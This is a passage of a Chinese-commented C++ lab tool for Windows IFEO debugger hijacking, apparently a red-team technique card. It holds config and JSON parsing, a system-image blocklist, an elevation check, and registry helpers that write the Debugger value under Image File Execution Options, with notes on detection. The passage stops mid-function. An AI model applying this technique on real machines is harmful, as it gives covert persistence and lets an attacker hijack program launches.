    // ws：跳过 JSON 允许的空白字符
    void ws() { while (p < s.size() && std::isspace(static_cast<unsigned char>(s[p]))) ++p; }
    // lit：匹配 true/false/null 字面量，成功后前移游标
    bool lit(const char* v) {
        size_t n = std::strlen(v);
        if (s.compare(p, n, v)) return false;
        p += n; return true;
    }
    // hex4：读取 4 位十六进制码元；不足 4 位或非法字符返回 false
    bool hex4(unsigned int& out) {
        if (p + 4 > s.size()) return false;
        out = 0;
        for (int k = 0; k < 4; ++k) {
            char c = s[p++];
            int d = std::isdigit(static_cast<unsigned char>(c)) ? c - '0' :
                    (c >= 'a' && c <= 'f') ? c - 'a' + 10 :
                    (c >= 'A' && c <= 'F') ? c - 'A' + 10 : -1;
            if (d < 0) return false;
            out = (out << 4) | static_cast<unsigned int>(d);
        }
        return true;
    }
    // appendUtf8：把 \uXXXX 码点按 1–4 字节 UTF-8 编码追加到输出
    static void appendUtf8(std::string& o, unsigned int cp) {
        if (cp <= 0x7F) o += static_cast<char>(cp);
        else if (cp <= 0x7FF) {
            o += static_cast<char>(0xC0 | (cp >> 6));
            o += static_cast<char>(0x80 | (cp & 0x3F));
        } else if (cp <= 0xFFFF) {
            o += static_cast<char>(0xE0 | (cp >> 12));
            o += static_cast<char>(0x80 | ((cp >> 6) & 0x3F));
            o += static_cast<char>(0x80 | (cp & 0x3F));
        } else {
            o += static_cast<char>(0xF0 | (cp >> 18));
            o += static_cast<char>(0x80 | ((cp >> 12) & 0x3F));
            o += static_cast<char>(0x80 | ((cp >> 6) & 0x3F));
            o += static_cast<char>(0x80 | (cp & 0x3F));
        }
    }
    // parseString：解析双引号字符串并解码转义；未闭合、原始控制字符或非法转义返回 false
    bool parseString(std::string& out) {
        if (p >= s.size() || s[p++] != '"') return false;
        out.clear();
        while (p < s.size()) {
            unsigned char c = static_cast<unsigned char>(s[p++]);
            if (c == '"') return true;
            if (c < 0x20) return false;  // 原始控制字符非法
            // 普通字节（含 UTF-8 多字节序列）原样追加
            if (c != '\\') { out += static_cast<char>(c); continue; }
            if (p >= s.size()) return false;
            char e = s[p++];
            switch (e) {
                case '"': out += '"'; break; case '\\': out += '\\'; break;
                case '/': out += '/'; break; case 'b': out += '\b'; break;
                case 'f': out += '\f'; break; case 'n': out += '\n'; break;
                case 'r': out += '\r'; break; case 't': out += '\t'; break;
                case 'u': {
                    unsigned int cp = 0;
                    if (!hex4(cp)) return false;
                    if (cp >= 0xD800 && cp <= 0xDBFF) {  // 代理对
                        if (p + 2 > s.size() || s[p] != '\\' || s[p + 1] != 'u') return false;
                        p += 2; unsigned int lo = 0;
                        if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                        cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                    } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;  // 孤立低代理
                    appendUtf8(out, cp);
                    break;
                }
                default: return false;
            }
        }
        return false;
    }
    // digits：消费至少一位十进制数字，供数值词法复用
    bool digits() {
        if (p >= s.size() || !std::isdigit(static_cast<unsigned char>(s[p]))) return false;
        while (p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ++p;
        return true;
    }
    // parseNumber：校验可选负号、整数、小数与指数；禁止前导零，只验语法不转数值
    bool parseNumber() {
        if (p < s.size() && s[p] == '-') ++p;
        if (p < s.size() && s[p] == '0') ++p;
        else if (!digits()) return false;
        if (p < s.size() && s[p] == '.') { ++p; if (!digits()) return false; }
        if (p < s.size() && (s[p] == 'e' || s[p] == 'E')) {
            ++p; if (p < s.size() && (s[p] == '+' || s[p] == '-')) ++p;
            if (!digits()) return false;
        }
        return true;
    }
    // isKnown：只有四个顶层配置键会被提取，其余键仅做语法校验
    bool isKnown(const std::string& k) const {
        return k == "host_exe" || k == "debugger_exe" || k == "backup_reg" || k == "log_level";
    }
    // setField：把已知顶层键的字符串值写入对应字段并置存在标记
    void setField(const std::string& k, const std::string& v) {
        if (k == "host_exe") { hasHost = true; hostExe = v; }
        else if (k == "debugger_exe") { hasDebugger = true; debuggerExe = v; }
        else if (k == "backup_reg") { hasBackup = true; backupReg = v; }
        else if (k == "log_level") { hasLevel = true; logLevel = v; }
    }
    // parseValue：解析任意 JSON 值；对象拒绝重复键，已知键非字符串置 badType 供上层归 E_VERIFY
    bool parseValue() {
        if (++depth > 64) return false;  // 限制嵌套深度，避免栈耗尽
        bool isTop = (depth == 1);
        ws(); bool ok = false;
        if (p < s.size()) {
            char c = s[p]; std::string tmp;
            if (c == '{') {
                if (isTop) topObject = true;
                ++p; ws(); std::vector<std::string> seen; ok = true;
                if (p < s.size() && s[p] == '}') ++p;
                else for (;;) {
                    std::string key;
                    ws();
                    // 重复键按 E_JSON 拒绝，直接中断对象解析
                    if (!parseString(key) ||
                        std::find(seen.begin(), seen.end(), key) != seen.end()) { ok = false; break; }
                    seen.push_back(key);
                    if (isTop) keys.push_back(key);
                    ws();
                    if (p >= s.size() || s[p++] != ':') { ok = false; break; }
                    ws();
                    if (isTop && isKnown(key)) {
                        if (p < s.size() && s[p] == '"') {
                            std::string val;
                            if (!parseString(val)) { ok = false; break; }
                            setField(key, val);
                        } else {  // 非字符串仍完整校验语法，再归类型错误
                            badType = true;
                            if (!parseValue()) { ok = false; break; }
                        }
                    } else if (!parseValue()) { ok = false; break; }
                    ws();
                    if (p >= s.size()) { ok = false; break; }
                    if (s[p] == ',') { ++p; continue; }
                    if (s[p] == '}') { ++p; break; }
                    ok = false; break;
                }
            } else if (c == '[') {
                ++p; ws(); ok = true;
                if (p < s.size() && s[p] == ']') ++p;
                else for (;;) {
                    if (!parseValue()) { ok = false; break; }
                    ws();
                    if (p >= s.size()) { ok = false; break; }
                    if (s[p] == ',') { ++p; continue; }
                    if (s[p] == ']') { ++p; break; }
                    ok = false; break;
                }
            } else if (c == '"') ok = parseString(tmp);
            else if (c == 't') ok = lit("true");
            else if (c == 'f') ok = lit("false");
            else if (c == 'n') ok = lit("null");
            else ok = parseNumber();
        }
        --depth;
        return ok;
    }
    // parse：要求顶层为对象、完整消费且无尾随内容
    bool parse() {
        ws();
        if (p >= s.size() || s[p] != '{') return false;
        if (!parseValue()) return false;
        ws();
        return p == s.size() && topObject;
    }
};
```

条件：见卡头前提；本段另需输入文本已通过 BOM 与 UTF-8 校验且不超过 1 MiB；`MiniJson` 持有文本引用，调用期间文本必须保持有效。
检测/噪声：无独立行为，随主流程（配置加载）触发；纯内存解析，不产生文件、注册表或进程事件。

### 4. 选项结构、运行配置、用法与命令行解析

本段定义 `Options` 保存命令行显式值、`Config` 保存合并与归整后的运行配置（含解析出的 UTF-16 全路径与 IFEO 子键映像名），给出 `usage` 帮助文本，并由 `parseArgs` 解析模式与路径选项、校验模式互斥和非法组合。

```cpp
// IFEO调试器劫持.cpp 第 4/12 段：选项结构、运行配置、用法与命令行解析
// Options：命令行显式值；布尔标记区分命令行来源，供四层配置合并决定优先级
struct Options {
    std::string configPath, hostExe, debuggerExe, backupReg, logLevel;
    bool explicitConfig = false, cliHost = false, cliDebugger = false;
    bool cliBackup = false, cliLogLevel = false;
    bool selftest = false, apply = false, restore = false;
    bool noLaunch = false, useFilter = false;
};
// Config：合并并解析后的运行配置；含解析出的 UTF-16 全路径与 IFEO 子键映像名
struct Config {
    std::string hostExe, debuggerExe, backupReg, logLevel;
    bool selftest = false, apply = false, restore = false;
    bool noLaunch = false, useFilter = false;
    std::string configPath;
    bool jsonLoaded = false;
    std::wstring hostFullPathW, debuggerFullPathW, backupFullPathW, hostImageW, filterFullPathW;
    std::string hostImage, hostFullPathA, debuggerFullPathA;
};
// usage：向 stdout 打印本卡命令行优先级与安全边界说明，无输入/返回值
void usage() {
    std::printf("IFEO Debugger hijack lab tool (R-C2X-235, isolated test machine only)\n"
                "  --apply               backup, write Debugger (optional filter), then launch host\n"
                "  --restore             import backup or delete Debugger, then verify absent\n"
                "  --selftest            read-only checks (default when no mode is given)\n"
                "  --config <file>       JSON config (CLI > CSKF_* > JSON > macro default)\n"
                "  --host-exe <path>     self-owned host executable (image name becomes IFEO subkey)\n"
                "  --debugger-exe <path> self-owned debugger absolute path (bare name rejected)\n"
                "  --backup-reg <file>   .reg backup output path\n"
                "  --log-level <L>       DEBUG|INFO|WARN|ERROR\n"
                "  --use-filter          with --apply, also write UseFilter=1 and FilterFullPath\n"
                "  --no-launch           with --apply, write values but do not start host\n"
                "  --help                print this message\n");
}
// parseArgs：扫描 argv；缺值、未知参数、模式冲突或非法组合抛 CardError(1,"E_ARG")
Options parseArgs(int argc, char** argv) {
    Options o;
    for (int i = 1; i < argc; ++i) {
        std::string a(argv[i]);
        // 取选项值并前移游标；缺少值按参数错误退出 1
        auto need = [&](const char* name) -> const char* {
            if (i + 1 >= argc) throw CardError(1, "E_ARG", std::string(name) + " requires a value");
            return argv[++i];
        };
        if (a == "--help") { usage(); std::exit(0); }  // 帮助路径不进入配置
        else if (a == "--apply") o.apply = true;
        else if (a == "--restore") o.restore = true;
        else if (a == "--selftest") o.selftest = true;
        else if (a == "--use-filter") o.useFilter = true;
        else if (a == "--no-launch") o.noLaunch = true;
        else if (a == "--config") { o.configPath = need("--config"); o.explicitConfig = true; }
        else if (a == "--host-exe") { o.hostExe = need("--host-exe"); o.cliHost = true; }
        else if (a == "--debugger-exe") { o.debuggerExe = need("--debugger-exe"); o.cliDebugger = true; }
        else if (a == "--backup-reg") { o.backupReg = need("--backup-reg"); o.cliBackup = true; }
        else if (a == "--log-level") { o.logLevel = need("--log-level"); o.cliLogLevel = true; }
        else throw CardError(1, "E_ARG", "unknown argument: " + a);
    }
    // 模式互斥；未指定模式时默认只读自检，避免误写注册表
    if (o.apply && o.restore) throw CardError(1, "E_ARG", "--apply and --restore are mutually exclusive");
    if (o.selftest && (o.apply || o.restore))
        throw CardError(1, "E_ARG", "--selftest cannot be combined with --apply/--restore");
    if (!o.apply && !o.restore && !o.selftest) o.selftest = true;
    if ((o.useFilter || o.noLaunch) && !o.apply)
        throw CardError(1, "E_ARG", "--use-filter/--no-launch are only valid with --apply");
    return o;
}
```

条件：见卡头前提；`--debugger-exe`/`--backup-reg` 的值仅做非空取回，路径长度、格式与黑名单在 `prepareConfig` 校验；`--help` 打印后以退出码 0 结束，不读配置。
检测/噪声：参数解析阶段只读 `argv` 与内存，不写注册表、不访问系统；非法参数统一抛 `CardError(1,"E_ARG")` 并在 `main` 记 `fatal`。

### 5. 配置默认宏、文件/环境变量层与四层合并

本段定义四个配置默认宏（只用于隔离靶场演示），实现 `envOrNull`、`readConfigText` 与 `loadConfig`：按 `--config` > `CSKF_CONFIG` > 默认 `./cskf.json` 确定路径，读取并校验 JSON（≤1 MiB、无 BOM、合法 UTF-8、无重复键与尾随内容），按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏」合并四项配置，校验日志级别并记录未知字段 WARN 与 `config.loaded` 摘要。

```cpp
// IFEO调试器劫持.cpp 第 5/12 段：配置默认宏、文件/环境变量层与四层合并
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
// 默认值只用于隔离靶场演示；目标是自备宿主与自备调试器，不指向系统程序
#ifndef CSKF_HOST_EXE_DEFAULT
#define CSKF_HOST_EXE_DEFAULT "./host/demo-host.exe"
#endif
#ifndef CSKF_DEBUGGER_EXE_DEFAULT
#define CSKF_DEBUGGER_EXE_DEFAULT "C:\\lab\\persist\\demo-debugger.exe"
#endif
#ifndef CSKF_BACKUP_REG_DEFAULT
#define CSKF_BACKUP_REG_DEFAULT "./backup/host-ifeo.reg"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
// envOrNull：读取环境变量；未设置或为空串返回空串（按 D02 空值视为未设置）
std::string envOrNull(const char* name) {
    const char* v = std::getenv(name);
    return (v && *v) ? std::string(v) : std::string();
}
// readConfigText：以只读方式读取配置并限制 1 MiB；显式缺失按 E_ARG，默认缺失记 WARN 并跳过
std::string readConfigText(const std::wstring& path, bool explicitCfg, bool& loaded) {
    loaded = false;
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        // 默认配置不存在时允许跳过文件层；显式 --config/CSKF_CONFIG 缺失按 E_ARG
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) {
            if (explicitCfg) throw CardError(1, "E_ARG", "explicit config file not found");
            emitLog(2, "WARN", "config.default_missing", 0, "default config missing; defaults used");
            return {};
        }
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "config read denied");
        throw CardError(2, "E_INTERNAL", "config open failed: " + winErr(e));
    }
    std::string text; BYTE buf[4096]; DWORD got = 0;
    for (;;) {
        // 分块读取并累计，避免一次性按文件大小分配大缓冲
        if (!ReadFile(h, buf, sizeof(buf), &got, nullptr)) {
            DWORD e = GetLastError(); CloseHandle(h);
            // 读失败先关句柄；拒绝访问归 E_PERM，其余归 E_INTERNAL
            throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                            e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                            "config read failed: " + winErr(e));
        }
        if (!got) break;
        if (text.size() + got > kMaxCfgBytes) {
            CloseHandle(h); throw CardError(3, "E_JSON", "config exceeds 1 MiB");
        }
        text.append(reinterpret_cast<const char*>(buf), got);
    }
    CloseHandle(h);
    // 按 D02 拒绝 UTF-8 BOM、空文件与非 UTF-8 文本
    if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
        static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF)
        throw CardError(3, "E_JSON", "UTF-8 BOM not allowed");
    if (text.empty() || !validUtf8(text))
        throw CardError(3, "E_JSON", "empty or non-UTF-8 config");
    loaded = true;
    return text;
}
// loadConfig：按 CLI > CSKF_* > JSON 字段 > 编译期默认宏合并四个配置项并设置日志阈值
// 失败分支：JSON 语法/编码 E_JSON(3)、已知字段非字符串 E_VERIFY(3)、log_level 非枚举 E_ARG(1)
Config loadConfig(const Options& o) {
    // 确定配置路径：命令行 > CSKF_CONFIG > 默认 ./cskf.json
    const char* envCfg = std::getenv("CSKF_CONFIG");
    bool explicitCfg = o.explicitConfig;
    std::wstring cfgPathW;
    if (!o.configPath.empty()) cfgPathW = toWide(o.configPath.c_str());
    else if (envCfg && *envCfg) { explicitCfg = true; cfgPathW = toWide(envCfg); }
    else cfgPathW = toWide(CSKF_CONFIG_DEFAULT);
    bool loaded = false;
    std::string text = readConfigText(cfgPathW, explicitCfg, loaded);
    // JSON 层结果：四个字符串字段与顶层键名列表
    std::string jHost, jDbg, jBackup, jLevel;
    bool hasHost = false, hasDbg = false, hasBackup = false, hasLevel = false;
    std::vector<std::string> keys;
    if (loaded) {
        MiniJson j(text);
        // MiniJson 持有 text 引用，解析期间 text 不被修改
        if (!j.parse()) throw CardError(3, "E_JSON", "invalid JSON syntax or top-level not object");
        if (j.badType) throw CardError(3, "E_VERIFY", "config fields must be strings");
        hasHost = j.hasHost; jHost = j.hostExe;
        hasDbg = j.hasDebugger; jDbg = j.debuggerExe;
        hasBackup = j.hasBackup; jBackup = j.backupReg;
        hasLevel = j.hasLevel; jLevel = j.logLevel;
        keys = j.keys;
    }
    // 读取环境变量层；空串视为未设置，不覆盖下层
    std::string envHost = envOrNull("CSKF_HOST_EXE");
    std::string envDbg = envOrNull("CSKF_DEBUGGER_EXE");
    std::string envBackup = envOrNull("CSKF_BACKUP_REG");
    std::string envLevel = envOrNull("CSKF_LOG_LEVEL");
    Config c;
    // 四层优先级合并：命令行 > 环境变量 > JSON 字段 > 编译期默认宏
    c.hostExe = o.cliHost ? o.hostExe : !envHost.empty() ? envHost :
                hasHost ? jHost : std::string(CSKF_HOST_EXE_DEFAULT);
    c.debuggerExe = o.cliDebugger ? o.debuggerExe : !envDbg.empty() ? envDbg :
                    hasDbg ? jDbg : std::string(CSKF_DEBUGGER_EXE_DEFAULT);
    c.backupReg = o.cliBackup ? o.backupReg : !envBackup.empty() ? envBackup :
                  hasBackup ? jBackup : std::string(CSKF_BACKUP_REG_DEFAULT);
    c.logLevel = o.cliLogLevel ? o.logLevel : !envLevel.empty() ? envLevel :
                 hasLevel ? jLevel : std::string(CSKF_LOG_LEVEL_DEFAULT);
    // 校验日志级别枚举并立即生效，使后续校验与主流程日志按级别过滤
    int lv = levelOf(c.logLevel.c_str());
    if (lv < 0) throw CardError(1, "E_ARG", "LOG_LEVEL must be DEBUG/INFO/WARN/ERROR");
    g_logLevel = lv;
    // 保存模式与选项开关；--use-filter 与 --no-launch 仅命令行提供
    c.selftest = o.selftest; c.apply = o.apply; c.restore = o.restore;
    c.useFilter = o.useFilter; c.noLaunch = o.noLaunch;
    c.configPath = toAnsi(cfgPathW); c.jsonLoaded = loaded;
    // 未知字段只记键名 WARN，不打印值，避免误放内容进入日志
    for (const auto& k : keys) {
        if (k != "host_exe" && k != "debugger_exe" && k != "backup_reg" && k != "log_level")
            emitLog(2, "WARN", "config.unknown_field", 0, "unknown config field ignored: " + k);
    }
    emitLog(1, "INFO", "config.load", 0, "config layers resolved");
    emitLog(1, "INFO", "config.loaded", 0,
            "config loaded: host=" + c.hostExe + " debugger=" + c.debuggerExe +
            " backup=" + c.backupReg + " log_level=" + c.logLevel +
            " json_loaded=" + (loaded ? "true" : "false"));
    return c;
}
```

条件：见卡头前提；默认 `./cskf.json` 不存在时跳过文件层并记 WARN，显式 `--config`/`CSKF_CONFIG` 不存在退出 1、拒绝访问退出 4；JSON 语法或编码错误退出 3（`E_JSON`），已知字段非字符串退出 3（`E_VERIFY`）。
检测/噪声：`CreateFileW`/`ReadFile` 读取配置属于调用方受控目录内的文件访问（主机审计可能记录文件读取）；`config.loaded` 只记配置字符串与级别，不打印配置文件原文，不写注册表。

### 6. 路径归整、系统映像黑名单与管理员令牌检查

本段实现路径与安全检查：`lowerWide`、`getFullPathW`、`isBareFileName`、`baseNameW`、`isUnderWindowsDir`、`validateImageName`、`regularFileExistsW`、`fileSizeW` 与 `isElevated`；`prepareConfig` 解析三项路径全路径、提取 IFEO 子键映像名、拒绝裸文件名与黑名单/Windows 目录宿主，并在 `--apply` 时要求宿主与调试器文件存在，在 `--selftest` 时仅记缺失 WARN。

```cpp
// IFEO调试器劫持.cpp 第 6/12 段：路径归整、系统映像黑名单与管理员令牌检查
// lowerWide：把 UTF-16 字符串逐字符转小写，用于大小写无关比较（不改变原串）
std::wstring lowerWide(std::wstring s) {
    for (auto& ch : s) ch = static_cast<wchar_t>(std::towlower(ch));
    return s;
}
// getFullPathW：把输入路径解析为绝对全路径；失败或超长返回 false，输出参数 out
bool getFullPathW(const std::wstring& in, std::wstring& out) {
    DWORD n = GetFullPathNameW(in.c_str(), 0, nullptr, nullptr);
    if (!n) return false;
    std::wstring buf(static_cast<size_t>(n), L'\0');
    DWORD got = GetFullPathNameW(in.c_str(), n, &buf[0], nullptr);
    if (!got || got >= n) return false;
    buf.resize(static_cast<size_t>(got));
    out = buf; return true;
}
// isBareFileName：不含目录分隔符与盘符的裸文件名；Windows 会按系统目录解析，必须拒绝
bool isBareFileName(const std::string& s) {
    return s.find('\\') == std::string::npos && s.find('/') == std::string::npos &&
           s.find(':') == std::string::npos;
}
// baseNameW：取路径最后一个分隔符后的文件名；无分隔符时返回原串
std::wstring baseNameW(const std::wstring& p) {
    size_t pos = p.find_last_of(L"\\/");
    return pos == std::wstring::npos ? p : p.substr(pos + 1);
}
// isUnderWindowsDir：判断绝对路径是否落在 Windows 目录内，防止把系统目录文件当宿主
bool isUnderWindowsDir(const std::wstring& fullLower) {
    wchar_t win[MAX_PATH] = {};
    if (!GetWindowsDirectoryW(win, MAX_PATH)) return false;
    std::wstring wl = lowerWide(win);
    if (!wl.empty() && wl.back() != L'\\') wl += L'\\';
    return fullLower.compare(0, wl.size(), wl) == 0;
}
// validateImageName：校验映像名以 .exe 结尾且不在系统程序黑名单内；失败抛 E_ARG(1)
void validateImageName(const std::wstring& imageW, const char* which) {
    std::wstring lw = lowerWide(imageW);
    // 扩展名限制避免把非 PE 名称或异常键名写入 IFEO
    if (lw.size() <= 4 || lw.substr(lw.size() - 4) != L".exe")
        throw CardError(1, "E_ARG", std::string(which) + " image name must end with .exe");
    // 显式拒绝任务管理器、辅助功能与核心系统映像名，避免破坏登录或任务管理器
    for (const wchar_t* b : kBlockedImages)
        if (lw == b)
            throw CardError(1, "E_ARG", std::string(which) + " image name is blocked");
}
// regularFileExistsW：判断路径存在且不是目录；用于宿主、调试器、备份与 reg.exe 检查
bool regularFileExistsW(const std::wstring& p) {
    DWORD a = GetFileAttributesW(p.c_str());
    return a != INVALID_FILE_ATTRIBUTES && !(a & FILE_ATTRIBUTE_DIRECTORY);
}
// fileSizeW：取文件字节数，失败返回 -1；用于核对 reg export 产出的备份非空
long long fileSizeW(const std::wstring& p) {
    WIN32_FILE_ATTRIBUTE_DATA d{};
    if (!GetFileAttributesExW(p.c_str(), GetFileExInfoStandard, &d)) return -1;
    return (static_cast<long long>(d.nFileSizeHigh) << 32) | d.nFileSizeLow;
}
// isElevated：查询当前进程令牌 TokenElevation；失败返回 false，由调用方按 E_PERM 处理写 HKLM
bool isElevated() {
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return false;
    TOKEN_ELEVATION te{}; DWORD len = 0;
    BOOL ok = GetTokenInformation(tok, TokenElevation, &te, sizeof(te), &len);
    CloseHandle(tok);
    return ok && te.TokenIsElevated != 0;
}
// prepareConfig：解析全路径、提取 IFEO 子键映像名并执行黑名单/Windows 目录/裸文件名检查
// requireFiles 为 true 时要求宿主与调试器文件存在（E_VERIFY）；selftest 仅记缺失 WARN
void prepareConfig(Config& c, bool requireFiles) {
    // 宿主路径：D02 path 长度 ≤260；解析为全路径后取 basename 作为 IFEO 子键
    if (c.hostExe.empty() || c.hostExe.size() > 260)
        throw CardError(1, "E_ARG", "host_exe must be 1..260 chars");
    std::wstring hw = toWide(c.hostExe.c_str());
    if (hw.empty() || !getFullPathW(hw, c.hostFullPathW))
        throw CardError(1, "E_ARG", "host_exe path cannot be resolved");
    c.hostImageW = baseNameW(c.hostFullPathW);
    c.hostImage = toAnsi(c.hostImageW);
    validateImageName(c.hostImageW, "host_exe");
    if (isUnderWindowsDir(lowerWide(c.hostFullPathW)))
        throw CardError(1, "E_ARG", "host_exe must be a self-owned host outside the Windows directory");
    c.hostFullPathA = toAnsi(c.hostFullPathW);
    // 调试器路径：拒绝裸文件名（Windows 按系统目录解析），解析后写入绝对全路径
    if (c.debuggerExe.empty() || c.debuggerExe.size() > 260)
        throw CardError(1, "E_ARG", "debugger_exe must be 1..260 chars");
    if (isBareFileName(c.debuggerExe))
        throw CardError(1, "E_ARG", "debugger_exe must include a path; bare filename resolves in System32");
    std::wstring dw = toWide(c.debuggerExe.c_str());
    if (dw.empty() || !getFullPathW(dw, c.debuggerFullPathW))
        throw CardError(1, "E_ARG", "debugger_exe path cannot be resolved");
    validateImageName(baseNameW(c.debuggerFullPathW), "debugger_exe");
    c.debuggerFullPathA = toAnsi(c.debuggerFullPathW);
    // 备份路径：解析全路径并确保有文件名；父目录在 apply 时再创建
    if (c.backupReg.empty() || c.backupReg.size() > 260)
        throw CardError(1, "E_ARG", "backup_reg must be 1..260 chars");
    std::wstring bw = toWide(c.backupReg.c_str());
    if (bw.empty() || !getFullPathW(bw, c.backupFullPathW) ||
        baseNameW(c.backupFullPathW).empty())
        throw CardError(1, "E_ARG", "backup_reg path cannot be resolved");
    // 可选过滤值：FilterFullPath 固定取宿主全路径，与 UseFilter=1 一起写入
    c.filterFullPathW = c.hostFullPathW;
    // 文件存在性：apply 强制要求；selftest 只读提示缺失，不改变退出码
    if (requireFiles) {
        if (!regularFileExistsW(c.hostFullPathW))
            throw CardError(3, "E_VERIFY", "host_exe file not found");
        if (!regularFileExistsW(c.debuggerFullPathW))
            throw CardError(3, "E_VERIFY", "debugger_exe file not found");
    } else if (c.selftest) {
        if (!regularFileExistsW(c.hostFullPathW))
            emitLog(2, "WARN", "file.missing", 0, "host_exe file not found (selftest only)");
        if (!regularFileExistsW(c.debuggerFullPathW))
            emitLog(2, "WARN", "file.missing", 0, "debugger_exe file not found (selftest only)");
    }
}
```

条件：见卡头前提；`prepareConfig` 对宿主/调试器要求 `.exe` 且不在黑名单，`--apply` 另要求两者文件存在，且宿主不在 Windows 目录内；`GetFullPathNameW` 按当前工作目录解析相对路径。
检测/噪声：本段只调用 `GetFullPathNameW`/`GetFileAttributesW`/`GetWindowsDirectoryW`/`OpenProcessToken`/`GetTokenInformation` 等只读查询，不写注册表、不启动进程；校验失败在 `main` 记 `fatal` 并按 `CardError` 返回 1/3/4。

### 7. IFEO 键路径与注册表读写辅助

本段实现 IFEO 子键路径拼接与注册表读写原语：`regKeyForImage`/`regDisplayPath` 生成相对子键和带 `HKLM\` 前缀的展示路径，`keyExists` 与 `readStringValue` 只读查询（缺失不视为错误，权限拒绝归 `E_PERM`），`createKeyForWrite`、`setStringValue`、`setDwordValue` 负责创建子键并写入 `Debugger`、`UseFilter`、`FilterFullPath`。

```cpp
// IFEO调试器劫持.cpp 第 7/12 段：IFEO 键路径与注册表读写辅助
// regKeyForImage：拼接 HKLM 下的相对子键路径；映像名必须是 basename 而非完整路径
std::wstring regKeyForImage(const std::wstring& imageW) {
    return std::wstring(kIfeoBase) + L"\\" + imageW;
}
// regDisplayPath：带 HKLM\ 前缀的展示路径，供 reg.exe 参数与日志消息使用
std::wstring regDisplayPath(const std::wstring& imageW) {
    return L"HKLM\\" + regKeyForImage(imageW);
}
// keyExists：查询子键是否存在；只读打开，权限拒绝归 E_PERM(4)，其他错误归 E_INTERNAL(2)
bool keyExists(const std::wstring& subkey) {
    HKEY h = nullptr;
    LSTATUS st = RegOpenKeyExW(HKEY_LOCAL_MACHINE, subkey.c_str(), 0, KEY_READ, &h);
    if (st == ERROR_SUCCESS) { RegCloseKey(h); return true; }
    if (st == ERROR_FILE_NOT_FOUND || st == ERROR_PATH_NOT_FOUND) return false;
    if (st == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "registry read denied");
    throw CardError(2, "E_INTERNAL", "RegOpenKeyExW failed: " + winErr(static_cast<DWORD>(st)));
}
// readStringValue：读取 REG_SZ/REG_EXPAND_SZ 值；exists 表示值是否存在，缺失不视为错误
bool readStringValue(const std::wstring& subkey, const wchar_t* name,
                     std::wstring& out, bool& exists) {
    exists = false; out.clear();
    HKEY h = nullptr;
    LSTATUS st = RegOpenKeyExW(HKEY_LOCAL_MACHINE, subkey.c_str(), 0, KEY_QUERY_VALUE, &h);
    if (st == ERROR_FILE_NOT_FOUND || st == ERROR_PATH_NOT_FOUND) return false;
    if (st == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "registry read denied");
    if (st != ERROR_SUCCESS)
        throw CardError(2, "E_INTERNAL", "RegOpenKeyExW failed: " + winErr(static_cast<DWORD>(st)));
    DWORD type = 0, size = 0;
    st = RegQueryValueExW(h, name, nullptr, &type, nullptr, &size);
    if (st == ERROR_FILE_NOT_FOUND) { RegCloseKey(h); return false; }
    if (st == ERROR_ACCESS_DENIED) {
        RegCloseKey(h); throw CardError(4, "E_PERM", "registry query denied");
    }
    if (st != ERROR_SUCCESS) {
        RegCloseKey(h);
        throw CardError(2, "E_INTERNAL", "RegQueryValueExW failed: " + winErr(static_cast<DWORD>(st)));
    }
    // 只接受字符串类型；其他类型说明键被其他工具改写，按校验失败处理
    if (type != REG_SZ && type != REG_EXPAND_SZ) {
        RegCloseKey(h); throw CardError(3, "E_VERIFY", "registry value type is not REG_SZ");
    }
    // 分配足够宽度缓冲并二次调用取数据；size 为字节数，含结尾 NUL
    std::wstring buf(size / sizeof(wchar_t) + 1, L'\0');
    if (size > 0) {
        DWORD got = size;
        st = RegQueryValueExW(h, name, nullptr, &type,
                              reinterpret_cast<BYTE*>(&buf[0]), &got);
        if (st != ERROR_SUCCESS) {
            RegCloseKey(h);
            throw CardError(2, "E_INTERNAL", "RegQueryValueExW data failed: " +
                            winErr(static_cast<DWORD>(st)));
        }
        size = got;
    }
    RegCloseKey(h);
    // 按返回字节数折算宽度长度；再以第一个 NUL 截断 REG_SZ 尾部零填充
    buf.resize(size / sizeof(wchar_t) + (size % sizeof(wchar_t) ? 1 : 0));
    size_t z = buf.find(L'\0');
    if (z != std::wstring::npos) buf.resize(z);
    out = buf; exists = true;
    return true;
}
// createKeyForWrite：创建或打开子键并申请 KEY_SET_VALUE|KEY_QUERY_VALUE；权限拒绝归 E_PERM
HKEY createKeyForWrite(const std::wstring& subkey) {
    HKEY h = nullptr; DWORD disp = 0;
    LSTATUS st = RegCreateKeyExW(HKEY_LOCAL_MACHINE, subkey.c_str(), 0, nullptr,
                                 REG_OPTION_NON_VOLATILE,
                                 KEY_SET_VALUE | KEY_QUERY_VALUE, nullptr, &h, &disp);
    if (st == ERROR_ACCESS_DENIED)
        throw CardError(4, "E_PERM", "registry write denied (administrator token required)");
    if (st != ERROR_SUCCESS)
        throw CardError(2, "E_INTERNAL", "RegCreateKeyExW failed: " + winErr(static_cast<DWORD>(st)));
    return h;
}
// setStringValue：写入 REG_SZ 值（含结尾 NUL）；权限拒绝归 E_PERM，其他错误归 E_INTERNAL
void setStringValue(HKEY h, const wchar_t* name, const std::wstring& value) {
    DWORD bytes = static_cast<DWORD>((value.size() + 1) * sizeof(wchar_t));
    LSTATUS st = RegSetValueExW(h, name, 0, REG_SZ,
